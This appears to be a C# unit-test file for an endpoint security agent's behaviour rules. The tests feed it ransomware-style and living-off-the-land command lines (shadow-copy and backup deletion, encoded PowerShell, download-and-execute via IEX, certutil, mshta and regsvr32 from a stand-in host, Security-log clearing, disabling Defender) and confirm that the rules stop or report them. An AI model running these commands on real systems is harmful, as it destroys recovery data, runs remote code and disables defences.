using Cyberfort.Agent.Core.Behaviour;

namespace Cyberfort.Agent.Tests;

public class BehaviourRuleTests
{
    private static IReadOnlyList<BehaviourMatch> Eval(string image, string? cmd, string? parent = @"C:\Windows\System32\cmd.exe") =>
        BehaviourRules.Evaluate(new ProcessStart(100, image, cmd, 50, parent));

    [Theory]
    [InlineData(@"C:\Windows\System32\vssadmin.exe", "vssadmin.exe  Delete   Shadows /all /quiet", "T1490.shadow-delete")]
    [InlineData(@"C:\Windows\System32\wbem\WMIC.exe", "wmic shadowcopy delete", "T1490.shadow-delete")]
    [InlineData(@"C:\Windows\System32\wbadmin.exe", "wbadmin delete catalog -quiet", "T1490.backup-delete")]
    [InlineData(@"C:\Windows\System32\bcdedit.exe", "bcdedit /set {default} recoveryenabled No", "T1490.recovery-off")]
    public void Backup_destruction_is_stopped(string image, string cmd, string rule)
    {
        var m = Assert.Single(Eval(image, cmd));
        Assert.Equal(rule, m.RuleId);
        Assert.Equal(BehaviourAction.Stop, m.Action);
    }

    [Theory]
    [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", "T1059.001.encoded")]
    [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')", "T1059.001.download-exec")]
    [InlineData(@"C:\Windows\System32\certutil.exe", "certutil -urlcache -split -f http://x.example/p.exe p.exe", "T1105.certutil-download")]
    [InlineData(@"C:\Windows\System32\mshta.exe", "mshta http://x.example/a.hta", "T1218.005.mshta")]
    [InlineData(@"C:\Windows\System32\regsvr32.exe", "regsvr32 /s /n /u /i:http://x.example/a.sct scrobj.dll", "T1218.010.regsvr32")]
    [InlineData(@"C:\Windows\System32\wevtutil.exe", "wevtutil cl Security", "T1070.001.clear-logs")]
    [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "Set-MpPreference -DisableRealtimeMonitoring $true", "T1562.001.defender-off")]
    public void Attacker_techniques_are_reported(string image, string cmd, string rule)
    {
        var all = Eval(image, cmd);
        Assert.Contains(all, m => m.RuleId == rule && m.Action == BehaviourAction.Alert);
    }

    [Fact]
    public void Word_starting_powershell_is_reported()
    {
        var m = Eval(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -c whoami", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE");
        Assert.Contains(m, x => x.RuleId == "T1204.office-child" && x.Title.StartsWith("Word", StringComparison.Ordinal));
    }

    [Theory]
    [InlineData(@"C:\Windows\System32\vssadmin.exe", "vssadmin list shadows")]
    [InlineData(@"C:\Windows\System32\vssadmin.exe", null)]
    [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -File C:\\scripts\\backup.ps1")]
    [InlineData(@"C:\Windows\System32\certutil.exe", "certutil -hashfile setup.exe SHA256")]
    [InlineData(@"C:\Windows\System32\wevtutil.exe", "wevtutil qe System /c:5")]
    [InlineData(@"C:\Windows\System32\bcdedit.exe", "bcdedit /enum")]
    [InlineData(@"C:\Program Files\Notepad++\notepad++.exe", "notepad++ delete shadows.txt")]
    public void Everyday_use_is_not_flagged(string image, string? cmd) => Assert.Empty(Eval(image, cmd));
}
